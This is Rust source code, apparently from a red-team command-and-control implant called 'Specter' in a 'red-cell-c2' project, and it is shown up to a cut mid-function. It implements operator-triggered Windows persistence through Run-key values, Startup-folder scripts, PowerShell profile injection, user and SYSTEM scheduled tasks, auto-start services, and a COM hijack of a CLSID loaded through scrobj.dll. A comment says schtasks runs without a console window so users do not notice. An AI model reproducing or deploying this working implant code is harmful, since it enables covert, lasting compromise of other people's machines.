//! Persistence mechanism install/remove handlers.

use std::path::{Path, PathBuf};

use red_cell_common::demon::PhantomPersistOp;
use tracing::warn;

use super::{
    DispatchResult, error_output_response, parse_bytes_le, parse_u32_le, text_output_response,
};

// ─── COMMAND_PERSIST (3000) ─────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum SpecterPersistMethod {
    /// 注册表 `HKCU\...\CurrentVersion\Run` 值：用户登录时由 Explorer 拉起。
    RegistryRunKey = 1,
    /// 启动文件夹里的 `.cmd`：用户登录时由 Explorer 执行。
    StartupFolder = 2,
    /// PowerShell 配置文件里的标记块：用户下次打开 PowerShell 时执行。
    PowerShellProfile = 3,
    /// 计划任务，当前用户登录时触发（`/sc onlogon`），不需要管理员。
    ScheduledTaskUser = 4,
    /// 计划任务，开机时以 SYSTEM 身份触发（`/sc onstart /ru SYSTEM`），需要管理员令牌。
    ScheduledTaskSystem = 5,
    /// Windows 服务，开机自启（`SERVICE_AUTO_START`），需要管理员令牌。
    Service = 6,
    /// COM 劫持：覆盖当前用户下的 CLSID，Explorer 登录后实例化该对象时加载载荷。
    ComHijack = 7,
}

impl TryFrom<u32> for SpecterPersistMethod {
    type Error = &'static str;

    fn try_from(value: u32) -> Result<Self, Self::Error> {
        match value {
            1 => Ok(Self::RegistryRunKey),
            2 => Ok(Self::StartupFolder),
            3 => Ok(Self::PowerShellProfile),
            4 => Ok(Self::ScheduledTaskUser),
            5 => Ok(Self::ScheduledTaskSystem),
            6 => Ok(Self::Service),
            7 => Ok(Self::ComHijack),
            _ => Err("unknown Specter persist method"),
        }
    }
}

pub(super) const SPECTER_PERSIST_MARKER: &str = "# red-cell-c2:specter";
#[cfg(any(windows, test))]
pub(super) const SPECTER_RUN_VALUE_NAME: &str = "RedCellC2";
#[cfg(any(windows, test))]
pub(super) const SPECTER_STARTUP_FILE_NAME: &str = "RedCellC2.cmd";

/// 当前用户计划任务的名称：`schtasks /tn` 与「任务计划程序」里看到的是同一个值。
const SPECTER_SCHEDULED_TASK_NAME: &str = "RedCellC2";

/// SYSTEM 计划任务的名称：必须和当前用户任务分开。
/// 两个作用域在任务计划程序里都落在同一个根目录，同名就是互相覆盖；
/// 分开命名后两种持久化可以同时存在，卸载也各删各的。
const SPECTER_SYSTEM_SCHEDULED_TASK_NAME: &str = "RedCellC2System";

/// 按触发器作用域取任务名；安装、删除、回传文案共用这一份映射，避免三处手写不一致。
fn scheduled_task_name(scope: ScheduledTaskScope) -> &'static str {
    match scope {
        ScheduledTaskScope::CurrentUser => SPECTER_SCHEDULED_TASK_NAME,
        ScheduledTaskScope::System => SPECTER_SYSTEM_SCHEDULED_TASK_NAME,
    }
}

/// Windows 服务短名：SCM 内部标识，创建后不能改，删除也必须用同一个名字。
const SPECTER_SERVICE_NAME: &str = "RedCellC2";

/// Windows 服务显示名：services.msc 里给人看的名字，和短名分开便于操作员辨认。
const SPECTER_SERVICE_DISPLAY_NAME: &str = "Red Cell";

/// 被覆盖的 COM 类 id：`{42aedc87-2188-41fd-b9a3-0c966feabec1}`（MruPidlList）。
/// Explorer 在用户登录后会创建该对象，因此 HKCU 下的同名 CLSID 覆盖会在登录后生效。
const COM_HIJACK_CLSID: &str = "{42aedc87-2188-41fd-b9a3-0c966feabec1}";

/// scriptlet 文件 `<registration classid>` 用的类 id；与被劫持的 CLSID 故意不同，
/// 避免 scriptlet 自注册时改写同一个键，导致删除时连自己一起清掉。
const COM_SCRIPTLET_CLASS_ID: &str = "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}";

/// Windows 自带 scriptlet COM 宿主的相对路径：它按 `ScriptletURL` 加载 `.sct`，
/// 这样不用编译 DLL 也能让 COM 劫持真正执行命令。
const SCROBJ_DLL_RELATIVE_PATH: &str = "System32\\scrobj.dll";

/// 启动外部命令时不弹黑窗的进程创建标志（Win32 Process Creation Flags 的 `CREATE_NO_WINDOW`）。
/// 不设置的话 schtasks.exe 会闪一下控制台，等于告诉用户「有人在本机动手」。
#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

/// `.sct` 脚本文件名：落盘在用户本地目录，COM 劫持写入的 `ScriptletURL` 指向它。
#[cfg(any(windows, test))]
pub(super) const SPECTER_COM_SCRIPTLET_FILE_NAME: &str = "RedCellC2.sct";

/// SCM 的 `DELETE` 访问位（WinNT.h 的 `DELETE` = 0x00010000）。
/// windows-sys 的 Services 模块没有导出这个常量，因此在这里显式定义并注释出处。
#[cfg(windows)]
const SERVICE_DELETE_ACCESS: u32 = 0x0001_0000;

/// 计划任务的触发器身份：决定注册位置和需要的权限。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum ScheduledTaskScope {
    /// 当前用户登录时运行（`/sc onlogon`）；写用户任务库，不需要管理员。
    CurrentUser,
    /// 开机时以 SYSTEM 身份运行（`/sc onstart /ru SYSTEM`）；需要管理员令牌，否则 schtasks 报拒绝访问。
    System,
}

#[derive(Debug, Clone)]
struct PersistPaths {
    registry_run_value: PathBuf,
    startup_script: PathBuf,
    powershell_profile: PathBuf,
    /// 被劫持 CLSID 的 `ScriptletURL` 指向的 `.sct` 文件位置（HKCU 生效，故放用户目录）。
    #[cfg(any(windows, test))]
    com_scriptlet: PathBuf,
    /// 以下三个 stub 路径只服务测试替身，生产构建不会创建这些文件。
    #[cfg(test)]
    scheduled_task_stub: PathBuf,
    #[cfg(test)]
    service_stub: PathBuf,
    #[cfg(test)]
    com_hijack_stub: PathBuf,
}

/// Handle `CommandPersist` (ID 3000): install or remove a Windows persistence mechanism.
///
/// Incoming payload (LE):
/// `[method: u32][op: u32][command: bytes?]`
///
/// The `command` field is a UTF-8 length-prefixed byte string and is only present for
/// install requests. Success emits `CommandOutput`; failures emit `BeaconOutput /
/// ErrorMessage`, mirroring how the teamserver surfaces operator task output.
pub(super) fn handle_persist(payload: &[u8]) -> DispatchResult {
    let mut offset = 0;

    let method_raw = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPersist: failed to parse method: {e}");
            return error_output_response(&format!("CommandPersist: failed to parse method: {e}"));
        }
    };

    let op_raw = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandPersist: failed to parse operation: {e}");
            return error_output_response(&format!(
                "CommandPersist: failed to parse operation: {e}"
            ));
        }
    };

    let method = match SpecterPersistMethod::try_from(method_raw) {
        Ok(v) => v,
        Err(_) => {
            return error_output_response(&format!("unknown Specter persist method {method_raw}"));
        }
    };

    let op = match PhantomPersistOp::try_from(op_raw) {
        Ok(v) => v,
        Err(_) => {
            return error_output_response(&format!("unknown Specter persist operation {op_raw}"));
        }
    };

    let command = match op {
        PhantomPersistOp::Install => match parse_bytes_le(payload, &mut offset) {
            Ok(bytes) => {
                let text = String::from_utf8_lossy(&bytes).trim().to_string();
                if text.is_empty() {
                    return error_output_response(
                        "Specter persist install command cannot be empty",
                    );
                }
                text
            }
            Err(e) => {
                warn!("CommandPersist: failed to parse install command: {e}");
                return error_output_response(&format!(
                    "CommandPersist: failed to parse install command: {e}"
                ));
            }
        },
        PhantomPersistOp::Remove => String::new(),
    };

    let result = match method {
        SpecterPersistMethod::RegistryRunKey => persist_registry_run_key(op, &command),
        SpecterPersistMethod::StartupFolder => persist_startup_folder(op, &command),
        SpecterPersistMethod::PowerShellProfile => persist_powershell_profile(op, &command),
        SpecterPersistMethod::ScheduledTaskUser => {
            persist_scheduled_task(op, &command, ScheduledTaskScope::CurrentUser)
        }
        SpecterPersistMethod::ScheduledTaskSystem => {
            persist_scheduled_task(op, &command, ScheduledTaskScope::System)
        }
        SpecterPersistMethod::Service => persist_service(op, &command),
        SpecterPersistMethod::ComHijack => persist_com_hijack(op, &command),
    };

    match result {
        Ok(message) => text_output_response(&message),
        Err(message) => error_output_response(&message),
    }
}

pub(super) fn persist_registry_run_key(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    match persist_registry_run_key_impl(op, command) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("registry run key persistence failed: {message}")),
    }
}

pub(super) fn persist_startup_folder(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    let paths = persist_paths()?;
    let script_path = paths.startup_script;

    match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = read_existing_text(&script_path)? {
                if existing == startup_script_contents(command) {
                    return Ok(format!(
                        "startup folder persistence already present at {}",
                        script_path.display()
                    ));
                }
            }

            write_text_file(&script_path, &startup_script_contents(command))?;
            Ok(format!("startup folder persistence installed at {}", script_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !script_path.exists() {
                return Ok(format!(
                    "startup folder persistence not found at {}",
                    script_path.display()
                ));
            }
            std::fs::remove_file(&script_path)
                .map_err(|e| format!("remove {}: {e}", script_path.display()))?;
            Ok(format!("startup folder persistence removed from {}", script_path.display()))
        }
    }
}

pub(super) fn persist_powershell_profile(
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    let paths = persist_paths()?;
    let profile_path = paths.powershell_profile;
    let begin_marker = format!("# BEGIN {SPECTER_PERSIST_MARKER}");
    let end_marker = format!("# END {SPECTER_PERSIST_MARKER}");

    let existing = read_existing_text(&profile_path)?.unwrap_or_default();

    match op {
        PhantomPersistOp::Install => {
            if existing.contains(&begin_marker) {
                let stored = extract_delimited_command(&existing, &begin_marker, &end_marker);
                if stored.as_deref() == Some(command) {
                    return Ok(format!(
                        "PowerShell profile persistence already present at {}",
                        profile_path.display()
                    ));
                }
                // Command changed — replace the existing block.
                let without_block = remove_delimited_block(&existing, &begin_marker, &end_marker);
                let block = format!("\n{begin_marker}\n{command}\n{end_marker}\n");
                write_text_file(&profile_path, &format!("{without_block}{block}"))?;
                return Ok(format!(
                    "PowerShell profile persistence updated at {}",
                    profile_path.display()
                ));
            }

            let block = format!("\n{begin_marker}\n{command}\n{end_marker}\n");
            write_text_file(&profile_path, &format!("{existing}{block}"))?;
            Ok(format!("PowerShell profile persistence installed at {}", profile_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !existing.contains(&begin_marker) {
                return Ok(format!(
                    "PowerShell profile persistence not found at {}",
                    profile_path.display()
                ));
            }

            let new_content = remove_delimited_block(&existing, &begin_marker, &end_marker);
            write_text_file(&profile_path, &new_content)?;
            Ok(format!("PowerShell profile persistence removed from {}", profile_path.display()))
        }
    }
}

fn startup_script_contents(command: &str) -> String {
    format!("@echo off\r\n{command}\r\n")
}

fn remove_delimited_block(text: &str, begin: &str, end: &str) -> String {
    let mut result = String::with_capacity(text.len());
    let mut inside = false;

    for line in text.lines() {
        if line.trim() == begin {
            inside = true;
            continue;
        }
        if inside {
            if line.trim() == end {
                inside = false;
            }
            continue;
        }
        result.push_str(line);
        result.push('\n');
    }

    result
}

/// Returns the content between `begin` and `end` marker lines (exclusive), joined with `\n`.
/// Returns `None` when the begin marker is not found.
fn extract_delimited_command(text: &str, begin: &str, end: &str) -> Option<String> {
    let mut inside = false;
    let mut lines: Vec<&str> = Vec::new();

    for line in text.lines() {
        if line.trim() == begin {
            inside = true;
            continue;
        }
        if inside {
            if line.trim() == end {
                break;
            }
            lines.push(line);
        }
    }

    if inside || !lines.is_empty() { Some(lines.join("\n")) } else { None }
}

fn read_existing_text(path: &Path) -> Result<Option<String>, String> {
    if !path.exists() {
        return Ok(None);
    }
    std::fs::read_to_string(path).map(Some).map_err(|e| format!("read {}: {e}", path.display()))
}

pub(super) fn write_text_file(path: &Path, contents: &str) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|e| format!("create {}: {e}", parent.display()))?;
    }
    std::fs::write(path, contents).map_err(|e| format!("write {}: {e}", path.display()))
}

fn persist_paths() -> Result<PersistPaths, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return Ok(paths);
    }

    #[cfg(windows)]
    {
        let appdata = std::env::var_os("APPDATA").ok_or_else(|| "APPDATA not set".to_string())?;
        let userprofile =
            std::env::var_os("USERPROFILE").ok_or_else(|| "USERPROFILE not set".to_string())?;

        let startup_script = PathBuf::from(&appdata)
            .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup")
            .join(SPECTER_STARTUP_FILE_NAME);
        let powershell_profile = PathBuf::from(&userprofile)
            .join("Documents\\WindowsPowerShell\\Microsoft.PowerShell_profile.ps1");
        // COM 劫持只写 HKCU，影响范围仅限当前用户，脚本文件放用户本地目录即可，不需要管理员。
        let localappdata = std::env::var_os("LOCALAPPDATA")
            .map(PathBuf::from)
            .unwrap_or_else(|| PathBuf::from(&userprofile).join("AppData\\Local"));
        let data_dir = localappdata.join("RedCellC2");

        Ok(PersistPaths {
            registry_run_value: PathBuf::from(format!(
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\{SPECTER_RUN_VALUE_NAME}"
            )),
            startup_script,
            powershell_profile,
            #[cfg(any(windows, test))]
            com_scriptlet: data_dir.join(SPECTER_COM_SCRIPTLET_FILE_NAME),
            #[cfg(test)]
            scheduled_task_stub: data_dir.join("schtasks.stub"),
            #[cfg(test)]
            service_stub: data_dir.join("service.stub"),
            #[cfg(test)]
            com_hijack_stub: data_dir.join("com_hijack.stub"),
        })
    }

    #[cfg(not(windows))]
    {
        Err("CommandPersist is only available on Windows builds".to_string())
    }
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn persist_registry_run_key_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    // Tests redirect persistence into a temporary directory (see `TestPersistGuard`).
    // Honour that override so the suite never touches the real `HKCU\...\Run` key,
    // which requires write access and would leak state across runs.
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_registry_run_key_stub(&paths.registry_run_value, op, command);
    }

    use windows_sys::Win32::Foundation::ERROR_FILE_NOT_FOUND;
    use windows_sys::Win32::System::Registry::{
        HKEY, HKEY_CURRENT_USER, KEY_QUERY_VALUE, KEY_SET_VALUE, KEY_WOW64_64KEY, KEY_WRITE,
        REG_OPTION_NON_VOLATILE, REG_SZ, RRF_RT_REG_SZ, RegCloseKey, RegCreateKeyExW,
        RegDeleteValueW, RegGetValueW, RegSetValueExW,
    };

    let subkey: Vec<u16> =
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run\0".encode_utf16().collect();
    let value_name: Vec<u16> = format!("{SPECTER_RUN_VALUE_NAME}\0").encode_utf16().collect();

    let mut key: HKEY = core::ptr::null_mut();
    let status = unsafe {
        RegCreateKeyExW(
            HKEY_CURRENT_USER,
            subkey.as_ptr(),
            0,
            core::ptr::null_mut(),
            REG_OPTION_NON_VOLATILE,
            // RegGetValueW 需要 KEY_QUERY_VALUE，RegSetValueExW 需要 KEY_SET_VALUE；
            // 缺少查询权限时，真实 Windows 上任何「先查后写」都会返回 ERROR_ACCESS_DENIED。
            KEY_WRITE | KEY_QUERY_VALUE | KEY_SET_VALUE | KEY_WOW64_64KEY,
            core::ptr::null(),
            &mut key,
            core::ptr::null_mut(),
        )
    };
    if status != 0 {
        return Err(format!("RegCreateKeyExW failed with {status}"));
    }

    fn query_registry_string(key: HKEY, value_name: &[u16]) -> Result<Option<String>, String> {
        let mut required = 0u32;
        let status = unsafe {
            RegGetValueW(
                key,
                core::ptr::null(),
                value_name.as_ptr(),
                RRF_RT_REG_SZ,
                core::ptr::null_mut(),
                core::ptr::null_mut(),
                &mut required,
            )
        };

        if status == ERROR_FILE_NOT_FOUND {
            return Ok(None);
        }
        if status != 0 {
            return Err(format!("RegGetValueW(size) failed with {status}"));
        }

        let mut buffer = vec![0u8; required as usize];
        let status = unsafe {
            RegGetValueW(
                key,
                core::ptr::null(),
                value_name.as_ptr(),
                RRF_RT_REG_SZ,
                core::ptr::null_mut(),
                buffer.as_mut_ptr().cast(),
                &mut required,
            )
        };
        if status != 0 {
            return Err(format!("RegGetValueW(data) failed with {status}"));
        }

        let utf16: Vec<u16> =
            buffer.chunks_exact(2).map(|chunk| u16::from_le_bytes([chunk[0], chunk[1]])).collect();
        Ok(Some(String::from_utf16_lossy(&utf16).trim_end_matches('\0').to_string()))
    }

    fn set_registry_string(key: HKEY, value_name: &[u16], value: &str) -> Result<(), String> {
        let data: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
        let bytes = data
            .len()
            .checked_mul(2)
            .ok_or_else(|| "registry string length overflow".to_string())?;
        let bytes = u32::try_from(bytes).map_err(|_| "registry string too large".to_string())?;
        let status = unsafe {
            RegSetValueExW(key, value_name.as_ptr(), 0, REG_SZ, data.as_ptr().cast(), bytes)
        };
        if status == 0 { Ok(()) } else { Err(format!("RegSetValueExW failed with {status}")) }
    }

    let result = match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = query_registry_string(key, &value_name)? {
                if existing == command {
                    Ok(format!(
                        "registry run key persistence already present at {}",
                        persist_paths()?.registry_run_value.display()
                    ))
                } else {
                    set_registry_string(key, &value_name, command)?;
                    Ok(format!(
                        "registry run key persistence updated at {}",
                        persist_paths()?.registry_run_value.display()
                    ))
                }
            } else {
                set_registry_string(key, &value_name, command)?;
                Ok(format!(
                    "registry run key persistence installed at {}",
                    persist_paths()?.registry_run_value.display()
                ))
            }
        }
        PhantomPersistOp::Remove => {
            let delete_status = unsafe { RegDeleteValueW(key, value_name.as_ptr()) };
            if delete_status == 0 {
                Ok(format!(
                    "registry run key persistence removed from {}",
                    persist_paths()?.registry_run_value.display()
                ))
            } else if delete_status == ERROR_FILE_NOT_FOUND {
                Ok(format!(
                    "registry run key persistence not found at {}",
                    persist_paths()?.registry_run_value.display()
                ))
            } else {
                Err(format!("RegDeleteValueW failed with {delete_status}"))
            }
        }
    };

    unsafe { RegCloseKey(key) };
    result
}

// 只有 #[cfg(not(windows))] 的 persist_registry_run_key_impl 会调到它，
// Windows 宿主编译时该分支不存在，clippy 误判为死代码。
#[allow(dead_code)]
fn persist_registry_run_key_stub(
    value_path: &std::path::Path,
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    match op {
        PhantomPersistOp::Install => {
            if let Some(existing) = read_existing_text(value_path)? {
                if existing == command {
                    return Ok(format!(
                        "registry run key persistence already present at {}",
                        value_path.display()
                    ));
                }
            }
            write_text_file(value_path, command)?;
            Ok(format!("registry run key persistence installed at {}", value_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !value_path.exists() {
                return Ok(format!(
                    "registry run key persistence not found at {}",
                    value_path.display()
                ));
            }
            std::fs::remove_file(value_path)
                .map_err(|e| format!("remove {}: {e}", value_path.display()))?;
            Ok(format!("registry run key persistence removed from {}", value_path.display()))
        }
    }
}

#[cfg(not(windows))]
fn persist_registry_run_key_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let paths = persist_paths()?;
    persist_registry_run_key_stub(&paths.registry_run_value, op, command)
}

// ─── 计划任务持久化 ──────────────────────────────────────────────────────

pub(super) fn persist_scheduled_task(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    match persist_scheduled_task_impl(op, command, scope) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("scheduled task persistence failed: {message}")),
    }
}

/// 把一次 schtasks 调用翻译成参数列表；安装与删除走同一份事实，测试替身和真实执行共用。
#[cfg(any(windows, test))]
fn scheduled_task_arguments(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Vec<String> {
    match op {
        PhantomPersistOp::Install => {
            // 当前用户登录触发不需要管理员；SYSTEM 开机触发要写系统任务库，必须提权。
            let schedule = match scope {
                ScheduledTaskScope::CurrentUser => "onlogon",
                ScheduledTaskScope::System => "onstart",
            };
            let mut args: Vec<String> = vec![
                "/create".to_string(),
                "/tn".to_string(),
                scheduled_task_name(scope).to_string(),
                "/tr".to_string(),
                command.to_string(),
                "/sc".to_string(),
                schedule.to_string(),
                "/f".to_string(),
            ];
            if scope == ScheduledTaskScope::System {
                args.push("/ru".to_string());
                args.push("SYSTEM".to_string());
                args.push("/rl".to_string());
                args.push("HIGHEST".to_string());
            }
            args
        }
        PhantomPersistOp::Remove => vec![
            "/delete".to_string(),
            "/tn".to_string(),
            scheduled_task_name(scope).to_string(),
            "/f".to_string(),
        ],
    }
}

/// 人话描述触发器，用于回传文案；操作员看到就知道这条持久化靠什么被拉起。
fn describe_scheduled_task(scope: ScheduledTaskScope) -> &'static str {
    match scope {
        ScheduledTaskScope::CurrentUser => "current-user logon",
        ScheduledTaskScope::System => "SYSTEM startup",
    }
}

/// 判断 schtasks 的失败输出是否等价于「任务本来就不存在」。
/// 删除时这种情况必须当成功处理，否则重复卸载会一直报错。
#[cfg(any(windows, test))]
fn scheduled_task_missing(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    lower.contains("cannot find")
        || lower.contains("does not exist")
        || output.contains("找不到")
        || output.contains("不存在")
}

/// 测试替身：把本该传给 schtasks 的参数逐行写进 stub 文件，绝不真调 schtasks。
#[cfg(any(test, not(windows)))]
fn scheduled_task_stub(
    stub_path: &Path,
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    // 替身里「任务存在」就等于 stub 文件存在。删除前先判存在性，
    // 这样空库上重复卸载会像真实 schtasks 一样报 not found，而不是假装删掉了。
    if matches!(op, PhantomPersistOp::Remove) && !stub_path.exists() {
        return Ok(format!(
            "scheduled task persistence not found ({} trigger): {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    if matches!(op, PhantomPersistOp::Remove) {
        // 删掉 stub 等于任务已被移除，后续再删就会走到上面的 not found 分支。
        std::fs::remove_file(stub_path)
            .map_err(|e| format!("remove {}: {e}", stub_path.display()))?;
    } else {
        let args = scheduled_task_arguments(op, command, scope);
        write_text_file(stub_path, &args.join("\n"))?;
    }

    let verb = match op {
        PhantomPersistOp::Install => "installed",
        PhantomPersistOp::Remove => "removed",
    };
    Ok(format!(
        "scheduled task persistence {verb} ({} trigger) at {}",
        describe_scheduled_task(scope),
        stub_path.display()
    ))
}

#[cfg(windows)]
fn persist_scheduled_task_impl(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return scheduled_task_stub(&paths.scheduled_task_stub, op, command, scope);
    }

    use std::os::windows::process::CommandExt;
    use std::process::Command;

    let args = scheduled_task_arguments(op, command, scope);
    let output = Command::new("schtasks")
        .args(&args)
        .creation_flags(CREATE_NO_WINDOW)
        .output()
        .map_err(|e| format!("spawn schtasks: {e}"))?;

    let stdout = String::from_utf8_lossy(&output.stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
    let combined = format!("{stdout}\n{stderr}").trim().to_string();

    if output.status.success() {
        let verb = match op {
            PhantomPersistOp::Install => "installed",
            PhantomPersistOp::Remove => "removed",
        };
        return Ok(format!(
            "scheduled task persistence {verb} ({} trigger) as {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    // 删除一个本来就不存在的任务时 schtasks 也返回非 0，这是幂等卸载，不算失败。
    if matches!(op, PhantomPersistOp::Remove) && scheduled_task_missing(&combined) {
        return Ok(format!(
            "scheduled task persistence not found ({} trigger): {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    // 其余情况一律原样带出，包括「拒绝访问」——说明当前令牌不够，不能假装成功。
    Err(format!("schtasks exit {:?}: {combined}", output.status.code()))
}

#[cfg(not(windows))]
fn persist_scheduled_task_impl(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return scheduled_task_stub(&paths.scheduled_task_stub, op, command, scope);
    }
    let _ = (op, command, scope);
    Err("CommandPersist is only available on Windows builds".to_string())
}

// ─── Windows 服务持久化 ──────────────────────────────────────────────────

pub(super) fn persist_service(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    match persist_service_impl(op, command) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("service persistence failed: {message}")),
    }
}

/// 测试替身：记录本次要装/要删的服务，不碰真实 SCM。
#[cfg(any(test, not(windows)))]
fn persist_service_stub(
    stub_path: &Path,
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    // 替身里「服务已注册」就等于 stub 文件存在。删除前先判存在性，
    // 空库上重复卸载要像真实 OpenServiceW 一样报 not found，不能假装成功。
    if matches!(op, PhantomPersistOp::Remove) {
        if !stub_path.exists() {
            return Ok(format!("service persistence not found: {SPECTER_SERVICE_NAME}"));
        }
        std::fs::remove_file(stub_path)
            .map_err(|e| format!("remove {}: {e}", stub_path.display()))?;
        return Ok(format!(
            "service persistence removed: {SPECTER_SERVICE_NAME} ({})",
            stub_path.display()
        ));
    }

    // 这里必须真插值：早先写成 `{{SPECTER_SERVICE_NAME}}`，落盘的是字面量，
    // 从 stub 根本看不出实际服务名，测试也抓不到。
    let record = format!("install\n{SPECTER_SERVICE_NAME}\n{command}");
    write_text_file(stub_path, &record)?;
    Ok(format!("service persistence installed as {SPECTER_SERVICE_NAME} ({})", stub_path.display()))
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn persist_service_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_service_stub(&paths.service_stub, op, command);
    }

    use core::ptr;
    use windows_sys::Win32::Foundation::{
        ERROR_SERVICE_DOES_NOT_EXIST, ERROR_SERVICE_EXISTS, GetLastError,
    };
    use windows_sys::Win32::System::Services::{
        ChangeServiceConfigW, CloseServiceHandle, CreateServiceW, DeleteService, OpenSCManagerW,
        OpenServiceW, SC_MANAGER_CREATE_SERVICE, SERVICE_ALL_ACCESS, SERVICE_AUTO_START,
        SERVICE_CHANGE_CONFIG, SERVICE_ERROR_IGNORE, SERVICE_NO_CHANGE, SERVICE_WIN32_OWN_PROCESS,
    };

    let service_name: Vec<u16> = format!("{SPECTER_SERVICE_NAME}\0").encode_utf16().collect();
    let display_name: Vec<u16> =
        format!("{SPECTER_SERVICE_DISPLAY_NAME}\0").encode_utf16().collect();
    let binary_path: Vec<u16> = format!("{command}\0").encode_utf16().collect();

    // SAFETY: OpenSCManagerW 只读入常量指针并返回句柄；失败返回 null，下方已判空。
    let scm = unsafe { OpenSCManagerW(ptr::null(), ptr::null(), SC_MANAGER_CREATE_SERVICE) };
    if scm.is_null() {
        // SAFETY: GetLastError 无参数、无副作用。
        let error = unsafe { GetLastError() };
        return Err(format!("OpenSCManagerW failed with {error} (需要管理员令牌)"));
    }

    let result = (|| -> Result<String, String> {
        match op {
            PhantomPersistOp::Install => {
                // SAFETY: 所有 PCWSTR 参数都指向本函数栈上、以 NUL 结尾的 UTF-16 缓冲。
                let handle = unsafe {
                    CreateServiceW(
                        scm,
                        service_name.as_ptr(),
                        display_name.as_ptr(),
                        SERVICE_ALL_ACCESS,
                        SERVICE_WIN32_OWN_PROCESS,
                        SERVICE_AUTO_START,
                        SERVICE_ERROR_IGNORE,
                        binary_path.as_ptr(),
                        ptr::null(),
                        ptr::null_mut(),
                        ptr::null(),
                        ptr::null(),
                        ptr::null(),
                    )
                };
                if !handle.is_null() {
                    // SAFETY: handle 由 CreateServiceW 返回，关闭后不再使用。
                    unsafe { CloseServiceHandle(handle) };
                    return Ok(format!("service persistence installed as {SPECTER_SERVICE_NAME}"));
                }
                // SAFETY: GetLastError 无参数、无副作用。
                let error = unsafe { GetLastError() };
                if error != ERROR_SERVICE_EXISTS {
                    return Err(format!("CreateServiceW failed with {error}"));
                }
                // 服务已经存在：改写二进制路径，避免重复安装后仍跑旧载荷。
                // SAFETY: 同上，句柄判空后才使用。
                let existing =
                    unsafe { OpenServiceW(scm, service_name.as_ptr(), SERVICE_CHANGE_CONFIG) };
                if existing.is_null() {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("OpenServiceW(change) failed with {error}"));
                }
                // SAFETY: existing 是有效句柄；SERVICE_NO_CHANGE 表示该字段保持原值。
                let changed = unsafe {
                    ChangeServiceConfigW(
                        existing,
                        SERVICE_NO_CHANGE,
                        SERVICE_NO_CHANGE,
                        SERVICE_NO_CHANGE,
                        binary_path.as_ptr(),
                        ptr::null(),
                        ptr::null_mut(),
                        ptr::null(),
                        ptr::null(),
                        ptr::null(),
                        display_name.as_ptr(),
                    )
                };
                // SAFETY: 句柄用完即关，之后不再解引用。
                unsafe { CloseServiceHandle(existing) };
                if changed == 0 {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("ChangeServiceConfigW failed with {error}"));
                }
                Ok(format!("service persistence updated as {SPECTER_SERVICE_NAME}"))
            }
            PhantomPersistOp::Remove => {
                // SAFETY: 句柄判空后才使用。
                let handle =
                    unsafe { OpenServiceW(scm, service_name.as_ptr(), SERVICE_DELETE_ACCESS) };
                if handle.is_null() {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    if error == ERROR_SERVICE_DOES_NOT_EXIST {
                        return Ok(format!(
                            "service persistence not found: {SPECTER_SERVICE_NAME}"
                        ));
                    }
                    return Err(format!("OpenServiceW(delete) failed with {error}"));
                }
                // SAFETY: handle 有效；DeleteService 只标记删除，关闭句柄即生效。
                let deleted = unsafe { DeleteService(handle) };
                // SAFETY: 句柄用完即关。
                unsafe { CloseServiceHandle(handle) };
                if deleted == 0 {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("DeleteService failed with {error}"));
                }
                Ok(format!("service persistence removed: {SPECTER_SERVICE_NAME}"))
            }
